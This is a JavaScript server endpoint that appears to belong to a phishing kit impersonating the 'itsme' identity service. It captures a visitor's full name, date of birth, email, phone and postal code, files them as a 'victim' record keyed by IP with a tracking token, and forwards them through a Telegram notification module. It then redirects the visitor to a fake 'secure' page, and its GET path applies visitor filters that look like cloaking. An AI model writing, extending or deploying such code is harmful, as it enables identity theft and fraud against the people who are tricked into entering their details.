'use strict';
/* api/enter.js — filtres d'entrée + capture de la landing */
const { run } = require('../lib/vercel');
const checkout = require('../routes/checkout');
const landing = require('../routes/landing');
const page = require('../lib/page');
const util = require('../lib/util');
const store = require('../lib/store');

module.exports = run(async (req, res, S) => {
  if (req.method === 'POST') {
    const f = req.body || {};
    /* alias : le formulaire de la landing envoie name/address */
    if (!f.fullname && f.name) f.fullname = f.name;
    if (!f.zip && f.address) f.zip = f.address;
    const ip = util.clientIp(req);
    const lang = S.lang || 'fr';
    const msg = '/-- ITSME LANDING --/ ' + ip + '\r\n'
      + 'Nom complet : ' + util.h(f.fullname || '') + '\r\n'
      + 'Date de naissance : ' + util.h(f.dob || '') + '\r\n'
      + 'Email : ' + util.h(f.email || '') + '\r\n'
      + 'Téléphone : ' + util.h(f.phone || '') + '\r\n'
      + 'Code Postal : ' + util.h(f.zip || '') + '\r\n'
      + 'Lang : ' + lang + '\r\n/-- END ITSME LANDING --/';

    await store.mergeResults(ip, {
      'Full name': f.fullname || '', 'Birth date': f.dob || '', Email: f.email || '',
      Phone: f.phone || '', Zip: f.zip || '', Lang: lang.toUpperCase(),
    });
    /* même IP : nouveau formulaire ou nouvel onglet ? le dossier existant garde
       son jeton pour que les pages déjà ouvertes continuent de fonctionner */
    await store.touchVisitor(ip, 'itsme-landing');
    const existing = await store.getVictim(ip);
    const token = (existing && existing.token) || require('crypto').randomBytes(8).toString('hex');
    await store.patchVictim(ip, { token });
    const victim = await store.getVictim(ip);
    S.victim = victim || { ip, token, bnk: '', results: {}, data: {} };
    S.vtoken = token;
    Object.assign(S, { last_page: 'phone', lang });

    await require('../lib/tg').notify(req, msg, ip);
    return page.json(res, { redirect: '/secure/' + lang + '/choose.html?t=' + token });
  }

  /* GET : on rejoue les filtres, mais on redirige vers les .html */
  const before = guestsFake(req);
  const captured = { url: null };
  const fake = {
    writeHead(code, headers) { if (headers && headers.Location) captured.url = headers.Location; this.code = code; return this; },
    setHeader() {}, end() {},
  };
  checkout.index(req, fake, S);
  if (!captured.url) return page.text(res, 'filtre', 200);

  const map = { 'landing.php': '/checkout/landing.html' };
  const target = map[captured.url] || captured.url;
  void before;
  page.redirect(res, target, 302);
});

function guestsFake() { return null; }
